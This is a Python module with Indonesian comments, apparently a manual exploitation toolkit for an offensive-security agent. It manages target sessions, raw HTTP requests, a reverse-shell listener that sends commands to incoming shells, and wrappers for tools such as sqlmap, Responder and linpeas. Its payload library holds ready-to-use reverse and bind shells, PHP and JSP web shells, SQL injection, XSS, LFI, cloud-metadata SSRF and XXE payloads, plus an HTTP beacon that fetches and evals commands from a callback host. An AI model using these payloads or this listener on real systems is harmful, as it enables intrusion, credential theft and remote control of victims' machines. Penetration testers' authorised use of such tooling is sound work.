"""manual: toolkit eksploitasi manual dengan sesi, seperti alur appsec.

appsec:  discover -> session -> scan
manual:  open -> (request | shell | listener | payload | note)* -> close

Semua yang dikirim dan diterima dicatat ke transcript, jadi laporan bisa
dibangun dari bukti mentah, bukan dari ingatan.

    manual_open(target)                       mulai sesi
    manual_request(sid, "GET", "/login")       request mentah, cookie disimpan
    manual_payload("reverse_shell", lhost, lport)
    manual_listener(sid, 4444)                 dengarkan koneksi balik (jarigan sama)
    manual_listener_send(sid, "id\\n")          kirim ke shell yang masuk
    manual_listener_poll(sid)                  baca output baru
    manual_shell(sid, "php -r ...")            jalankan perintah lokal
    manual_log(sid) / manual_close(sid)
"""
from __future__ import annotations

import http.client
import json
import os
import re
import secrets
import shlex
import socket
import ssl
import subprocess
import threading
import time
import urllib.parse
from pathlib import Path

BASE = Path(os.environ.get("DECEPTICON_MANUAL_DIR", str(Path.home() / ".decepticon" / "manual")))
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36"

_listeners: dict[str, dict] = {}

# Tool eksternal yang boleh dijalankan lewat manual_run. Daftar putih, bukan
# shell bebas: argumen dipecah dengan shlex, tidak ada shell=True.
OFFSEC = Path("/data/workspace/offsec-tools")
TOOLS: dict[str, dict] = {
    "sqlmap": {"cmd": ["/usr/bin/sqlmap"], "cat": "web"},
    "commix": {"cmd": ["python3", str(OFFSEC / "commix/commix.py")], "cat": "web"},
    "xsstrike": {"cmd": ["/data/venvs/offsec/bin/python", str(OFFSEC / "XSStrike/xsstrike.py")], "cat": "web"},
    "sstimap": {"cmd": ["/data/venvs/offsec/bin/python", str(OFFSEC / "SSTImap/sstimap.py")], "cat": "web"},
    "dalfox": {"cmd": [str(OFFSEC / "bin/dalfox")], "cat": "web"},
    "ffuf": {"cmd": ["/usr/bin/ffuf"], "cat": "web"},
    "nmap": {"cmd": ["/usr/bin/nmap"], "cat": "network"},
    "masscan": {"cmd": ["/usr/bin/masscan"], "cat": "network"},
    "chisel": {"cmd": [str(OFFSEC / "bin/chisel")], "cat": "pivot"},
    "ligolo-agent": {"cmd": [str(OFFSEC / "ligolo/agent")], "cat": "pivot"},
    "certipy": {"cmd": ["/data/venvs/offsec/bin/certipy"], "cat": "ad"},
    "netexec": {"cmd": ["/data/venvs/offsec/bin/nxc"], "cat": "ad"},
    "impacket-getnpusers": {"cmd": ["/data/venvs/offsec/bin/python", "-m", "impacket.examples.GetNPUsers"], "cat": "ad"},
    "responder": {"cmd": ["python3", str(OFFSEC / "Responder/Responder.py")], "cat": "ad"},
    "linpeas": {"cmd": ["bash", str(OFFSEC / "peass/linpeas.sh")], "cat": "privesc"},
    "winpeas": {"cmd": [str(OFFSEC / "peass/winPEASx64.exe")], "cat": "privesc"},
}
_lock = threading.Lock()


# --- session state ---------------------------------------------------------
def _dir(sid: str) -> Path:
    d = BASE / sid
    if not d.exists():
        raise FileNotFoundError(f"sesi tidak ada: {sid}")
    return d


def _state(sid: str) -> dict:
    return json.loads((_dir(sid) / "state.json").read_text())


def _save(sid: str, state: dict) -> None:
    (_dir(sid) / "state.json").write_text(json.dumps(state, indent=1))


def _log(sid: str, kind: str, **data) -> None:
    entry = {"ts": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "kind": kind, **data}
    with (_dir(sid) / "transcript.jsonl").open("a") as fh:
        fh.write(json.dumps(entry)[:20000] + "\n")


def open_session(target: str, note: str = "") -> dict:
    """Buka sesi manual untuk satu target, simpan baseline respons."""
    BASE.mkdir(parents=True, exist_ok=True)
    sid = time.strftime("%Y%m%d-%H%M%S") + "-" + secrets.token_hex(3)
    d = BASE / sid
    (d / "http").mkdir(parents=True)
    state = {"session": sid, "target": target.rstrip("/"), "note": note,
             "created": int(time.time()), "cookies": {}, "requests": 0,
             "shells": 0, "listeners": []}
    _save(sid, state)
    baseline = request(sid, "GET", "/")
    return {"session": sid, "target": state["target"], "dir": str(d),
            "baseline": {k: baseline.get(k) for k in ("status", "len", "server")},
            "next": "manual_request / manual_payload / manual_listener"}


# --- HTTP ------------------------------------------------------------------
def request(sid: str, method: str, path: str, headers: dict | None = None,
            body: str = "", form: dict | None = None) -> dict:
    """Kirim request mentah ke target; cookie dari respons disimpan di sesi."""
    state = _state(sid)
    url = path if path.startswith("http") else state["target"] + (path if path.startswith("/") else "/" + path)
    p = urllib.parse.urlsplit(url)
    conn_cls = http.client.HTTPSConnection if p.scheme == "https" else http.client.HTTPConnection
    conn = conn_cls(p.hostname, p.port, timeout=25, context=CTX) if p.scheme == "https" else conn_cls(p.hostname, p.port, timeout=25)
    hdrs = {"User-Agent": UA, "Accept": "*/*"}
    if state["cookies"]:
        hdrs["Cookie"] = "; ".join(f"{k}={v}" for k, v in state["cookies"].items())
    if form is not None:
        body = urllib.parse.urlencode(form)
        hdrs["Content-Type"] = "application/x-www-form-urlencoded"
    hdrs.update(headers or {})
    target = (p.path or "/") + (("?" + p.query) if p.query else "")
    t0 = time.time()
    try:
        conn.request(method.upper(), target, body=body.encode() if body else None, headers=hdrs)
        resp = conn.getresponse()
        raw = resp.read(400000)
        status, rh, text = resp.status, dict(resp.getheaders()), raw.decode("utf-8", "replace")
    except Exception as exc:  # noqa: BLE001
        conn.close()
        _log(sid, "http_error", method=method, path=path, error=f"{type(exc).__name__}: {exc}")
        return {"status": 0, "error": f"{type(exc).__name__}: {exc}"}
    conn.close()
    for k, v in rh.items():
        if k.lower() == "set-cookie":
            name, _, rest = v.partition("=")
            state["cookies"][name.strip()] = rest.split(";")[0]
    state["requests"] += 1
    _save(sid, state)
    out = _dir(sid) / "http" / f"{state['requests']:03d}-{method.upper()}.txt"
    out.write_text(f"{method.upper()} {url}\n{json.dumps(hdrs, indent=1)}\n\n{body[:2000]}\n\n--- {status} ---\n{text}")
    _log(sid, "http", method=method.upper(), url=url, status=status, len=len(text),
         body=body[:500], response=text[:1500], file=str(out))
    return {"status": status, "len": len(text), "ms": int((time.time() - t0) * 1000),
            "server": rh.get("Server", ""), "headers": {k: v for k, v in rh.items()
            if k.lower() in ("server", "content-type", "location", "x-powered-by", "set-cookie")},
            "body": text[:4000], "saved": str(out)}


# --- local shell -----------------------------------------------------------
def shell(sid: str, cmd: str, timeout: int = 120) -> dict:
    """Jalankan perintah lokal di direktori sesi (untuk encode, build payload)."""
    d = _dir(sid)
    try:
        proc = subprocess.run(cmd, shell=True, cwd=d, capture_output=True, text=True, timeout=timeout)
        result = {"exit": proc.returncode, "out": proc.stdout[-8000:], "err": proc.stderr[-2000:]}
    except subprocess.TimeoutExpired:
        result = {"exit": -1, "out": "", "err": "timeout"}
    _log(sid, "shell", cmd=cmd, **{k: v for k, v in result.items() if k != "err"})
    return result


# --- listener / shell handler ---------------------------------------------
def listener(sid: str, port: int = 4444) -> dict:
    """Mulai listener TCP; koneksi balik ditangkap dan bisa dikirim perintah.

    Box ini tidak punya alamat publik, jadi listener hanya bisa dijangkau dari
    jaringan yang sama. Dari internet, pakai payload ``http_beacon`` lewat
    hostname OOB (HTTP keluar dari target, balasan lewat tunnel).
    """
    if sid in _listeners:
        return {"session": sid, "error": "listener sudah jalan", "port": _listeners[sid]["port"]}
    log_path = _dir(sid) / "listener.log"
    srv = socket.socket()
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.bind(("0.0.0.0", port))
    srv.listen(5)
    srv.settimeout(1)
    entry = {"port": port, "srv": srv, "conn": None, "addr": "", "log": log_path,
             "stop": False, "bytes": 0}
    with _lock:
        _listeners[sid] = entry

    def accept_loop() -> None:
        while not entry["stop"]:
            try:
                conn, addr = srv.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            conn.settimeout(1)
            entry["conn"], entry["addr"] = conn, f"{addr[0]}:{addr[1]}"
            with log_path.open("a") as fh:
                fh.write(f"[conn] {entry['addr']} {time.ctime()}\n")
            while not entry["stop"]:
                try:
                    data = conn.recv(8192)
                except socket.timeout:
                    continue
                except OSError:
                    break
                if not data:
                    break
                entry["bytes"] += len(data)
                with log_path.open("a") as fh:
                    fh.write(data.decode("utf-8", "replace"))
            with log_path.open("a") as fh:
                fh.write(f"\n[close] {entry['addr']} {time.ctime()}\n")
            entry["conn"] = None

    threading.Thread(target=accept_loop, daemon=True).start()
    state = _state(sid)
    state["listeners"].append(port)
    _save(sid, state)
    _log(sid, "listener_start", port=port)
    return {"session": sid, "port": port, "log": str(log_path),
            "payload_hint": f"pakai manual_payload dengan lhost=<ip publik> lport={port}"}


def listener_poll(sid: str) -> dict:
    """Baca output baru dari koneksi yang masuk."""
    entry = _listeners.get(sid) or {}
    log_path = _dir(sid) / "listener.log"
    pos = entry.get("read_pos", 0)
    text = log_path.read_text(errors="replace") if log_path.exists() else ""
    new = text[pos:]
    if entry:
        entry["read_pos"] = len(text)
    return {"session": sid, "connected": bool(entry.get("conn")),
            "peer": entry.get("addr", ""), "new": new[-8000:], "bytes": entry.get("bytes", 0)}


def listener_send(sid: str, data: str) -> dict:
    """Kirim perintah ke shell yang sedang terhubung."""
    entry = _listeners.get(sid)
    if not entry or not entry.get("conn"):
        return {"session": sid, "error": "tidak ada koneksi aktif"}
    try:
        entry["conn"].sendall(data.encode())
    except OSError as exc:
        return {"session": sid, "error": f"{type(exc).__name__}: {exc}"}
    _log(sid, "listener_send", data=data[:500])
    return {"session": sid, "sent": len(data)}


def listener_stop(sid: str) -> dict:
    entry = _listeners.pop(sid, None)
    if not entry:
        return {"session": sid, "stopped": False, "reason": "tidak ada listener"}
    entry["stop"] = True
    try:
        if entry.get("conn"):
            entry["conn"].close()
        entry["srv"].close()
    except OSError:
        pass
    _log(sid, "listener_stop", port=entry["port"], bytes=entry["bytes"])
    return {"session": sid, "stopped": True, "port": entry["port"], "bytes": entry["bytes"]}


# --- external tools --------------------------------------------------------
def tools() -> dict:
    """Tool manual yang terpasang, dikelompokkan per kategori."""
    out: dict[str, list[dict]] = {}
    for name, spec in TOOLS.items():
        available = Path(spec["cmd"][0]).exists() or (spec["cmd"][0] in ("python3", "bash"))
        out.setdefault(spec["cat"], []).append({"name": name, "available": available,
                                               "cmd": " ".join(spec["cmd"])})
    return {"categories": {k: sorted(v, key=lambda x: x["name"]) for k, v in sorted(out.items())},
            "available": sum(1 for v in out.values() for t in v if t["available"]),
            "total": len(TOOLS)}


def run_tool(sid: str, name: str, args: str = "", timeout: int = 300) -> dict:
    """Jalankan satu tool dari daftar putih di direktori sesi, output diringkas."""
    spec = TOOLS.get(name)
    if not spec:
        return {"error": f"tool tidak ada di daftar putih: {name}", "available": sorted(TOOLS)}
    cmd = spec["cmd"] + shlex.split(args)
    t0 = time.time()
    try:
        proc = subprocess.run(cmd, cwd=_dir(sid), capture_output=True, text=True, timeout=timeout)
        raw = (proc.stdout or "") + (("\n" + proc.stderr) if proc.stderr else "")
        result = {"tool": name, "exit": proc.returncode, "s": round(time.time() - t0, 1)}
    except subprocess.TimeoutExpired as exc:
        raw = (exc.stdout or "") + (exc.stderr or "")
        if isinstance(raw, bytes):
            raw = raw.decode("utf-8", "replace")
        result = {"tool": name, "exit": -1, "s": round(time.time() - t0, 1), "timeout": timeout}
    except FileNotFoundError:
        return {"tool": name, "error": "binary tidak ada", "cmd": " ".join(cmd)}
    from reflect import summarize
    summary = summarize(raw)
    out_file = _dir(sid) / f"tool-{name}-{int(time.time())}.log"
    out_file.write_text(raw)
    _log(sid, "tool", tool=name, args=args, exit=result["exit"], saved=str(out_file),
         summary=summary["summary"][:1500])
    return {**result, "cmd": " ".join(cmd), "summary": summary["summary"][:4000],
            "chars": summary["original_chars"], "saved": str(out_file)}


def privesc_enum(sid: str, os_name: str = "linux", timeout: int = 300) -> dict:
    """Jalankan PEASS di mesin ini dan tarik temuan penting dari output-nya."""
    name = "linpeas" if os_name != "windows" else "winpeas"
    run = run_tool(sid, name, "-q" if name == "linpeas" else "", timeout)
    text = run.get("summary", "")
    interesting = {
        "sudo": re.findall(r"^.*sudo.*NOPASSWD.*$", text, re.M | re.I)[:5],
        "suid": re.findall(r"^-rws.*$", text, re.M)[:8],
        "creds": re.findall(r"^.*(password|passwd|token|key).*$", text, re.M | re.I)[:8],
        "cve": re.findall(r"^.*CVE-[0-9-]+.*$", text, re.M)[:8],
    }
    return {"session": sid, "os": os_name, "exit": run.get("exit"),
            "interesting": {k: v for k, v in interesting.items() if v},
            "saved": run.get("saved"), "summary_head": text[:2000]}


# --- payload library -------------------------------------------------------
def _rl(lhost: str, lport: int) -> str:
    return f"{lhost} {lport}"


def payload(kind: str, lhost: str = "", lport: int = 0, os_name: str = "linux") -> dict:
    """Kumpulan payload nyata per kategori, siap salin atau dirakit ke request."""
    ip, port = lhost or "LHOST", lport or 4444
    lib: dict[str, list[dict]] = {
        "reverse_shell": [
            {"name": "bash", "payload": f"bash -i >& /dev/tcp/{ip}/{port} 0>&1"},
            {"name": "bash-196", "payload": f"bash -c 'bash -i >& /dev/tcp/{ip}/{port} 0>&1'"},
            {"name": "sh", "payload": f"sh -i >& /dev/tcp/{ip}/{port} 0>&1"},
            {"name": "nc-mkfifo", "payload": f"rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc {ip} {port} >/tmp/f"},
            {"name": "python3", "payload": f"python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{ip}\",{port}));[os.dup2(s.fileno(),f) for f in (0,1,2)];subprocess.call([\"/bin/sh\",\"-i\"])'"},
            {"name": "php", "payload": f"php -r '$s=fsockopen(\"{ip}\",{port});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"},
            {"name": "node", "payload": f"node -e \"require('child_process').exec('bash -i >& /dev/tcp/{ip}/{port} 0>&1')\""},
            {"name": "powershell", "payload": f"powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}};$c.Close()\""},
        ],
        "bind_shell": [
            {"name": "nc", "payload": f"nc -lvnp {port} -e /bin/sh"},
            {"name": "socat", "payload": f"socat TCP-LISTEN:{port},reuseaddr,fork EXEC:/bin/sh,pty,stderr,setsid,sigint,sane"},
        ],
        "web_shell": [
            {"name": "php", "payload": "<?php system($_GET['c']); ?>"},
            {"name": "php-min", "payload": "<?=`$_GET[0]`?>"},
            {"name": "jsp", "payload": "<% Runtime.getRuntime().exec(request.getParameter(\"c\")); %>"},
        ],
        "sqli": [
            {"name": "union-9", "payload": "' UNION SELECT 1,2,3,4,5,6,7,8,9-- -"},
            {"name": "error", "payload": "' AND extractvalue(1,concat(0x7e,(SELECT version()),0x7e))-- -"},
            {"name": "time", "payload": "' AND SLEEP(5)-- -"},
            {"name": "stacked", "payload": "'; SELECT pg_sleep(5);-- -"},
            {"name": "boolean", "payload": "' AND 1=1-- -"},
        ],
        "xss": [
            {"name": "img", "payload": "<img src=x onerror=alert(document.domain)>"},
            {"name": "svg", "payload": "<svg onload=alert(document.domain)>"},
            {"name": "polyglot", "payload": "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e"},
        ],
        "lfi": [
            {"name": "passwd", "payload": "../../../../../../etc/passwd"},
            {"name": "php-filter", "payload": "php://filter/convert.base64-encode/resource=index.php"},
            {"name": "php-input", "payload": "php://input"},
            {"name": "log-poison", "payload": "../../../../../../var/log/apache2/access.log"},
        ],
        "ssrf": [
            {"name": "metadata-aws", "payload": "http://169.254.169.254/latest/meta-data/iam/security-credentials/"},
            {"name": "metadata-gcp", "payload": "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"},
            {"name": "file", "payload": "file:///etc/passwd"},
            {"name": "gopher-redis", "payload": "gopher://127.0.0.1:6379/_INFO"},
            {"name": "dict", "payload": "dict://127.0.0.1:11211/stat"},
        ],
        "ssti": [
            {"name": "jinja", "payload": "{{7*7}}"},
            {"name": "freemarker", "payload": "${7*7}"},
            {"name": "erb", "payload": "<%= 7*7 %>"},
            {"name": "twig", "payload": "{{7*7}}"},
            {"name": "ruby", "payload": "#{7*7}"},
        ],
        "http_beacon": [
            {"name": "linux-loop", "payload": (
                f"while true; do c=$(curl -s http://{ip}/{port}/cmd); "
                f"[ -n \"$c\" ] && eval \"$c\" 2>&1 | curl -s -X POST --data-binary @- http://{ip}/{port}/out; "
                "sleep 3; done")},
            {"name": "windows-loop", "payload": (
                f"while($true){{$c=(iwr http://{ip}/{port}/cmd).Content; "
                "if($c){iex $c 2>&1|%{iwr -Method POST -Body $_ http://" + ip + "/" + str(port) + "/out}}; Start-Sleep 3}")},
        ],
        "xxe": [
            {"name": "classic", "payload": "<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY e SYSTEM \"file:///etc/passwd\">]><x>&e;</x>"},
            {"name": "oob", "payload": f"<?xml version=\"1.0\"?><!DOCTYPE x [<!ENTITY % p SYSTEM \"http://{ip}:{port}/xxe\"> %p;]><x>1</x>"},
        ],
    }
    items = lib.get(kind)
    if items is None:
        return {"error": f"jenis tidak dikenal: {kind}", "available": sorted(lib)}
    if kind == "http_beacon":
        items = [i for i in items]  # placeholder; ip/port diisi host OOB oleh pemanggil
    if kind in ("reverse_shell", "bind_shell") and os_name == "windows":
        items = [i for i in items if "powershell" in i["name"]] or items
    return {"kind": kind, "lhost": ip, "lport": port, "payloads": items,
            "note": ("reverse shell: jalankan manual_listener dulu, lalu pakai URL callback "
                     "oob_token kalau target butuh bukti tanpa shell")}


# --- notes / log / close ----------------------------------------------------
def note(sid: str, text: str) -> dict:
    _log(sid, "note", text=text)
    return {"session": sid, "noted": True}


def log(sid: str, limit: int = 50) -> dict:
    path = _dir(sid) / "transcript.jsonl"
    entries = [json.loads(line) for line in path.read_text().splitlines() if line.strip()]
    return {"session": sid, "entries": len(entries), "last": entries[-limit:]}


def close_session(sid: str) -> dict:
    if sid in _listeners:
        listener_stop(sid)
    state = _state(sid)
    log_path = _dir(sid) / "transcript.jsonl"
    entries = [json.loads(line) for line in log_path.read_text().splitlines() if line.strip()]
    kinds: dict[str, int] = {}
    for e in entries:
        kinds[e["kind"]] = kinds.get(e["kind"], 0) + 1
    state["closed"] = int(time.time())
    _save(sid, state)
    _log(sid, "close", summary=kinds)
    return {"session": sid, "target": state["target"], "requests": state["requests"],
            "kinds": kinds, "dir": str(_dir(sid)), "transcript": str(log_path)}
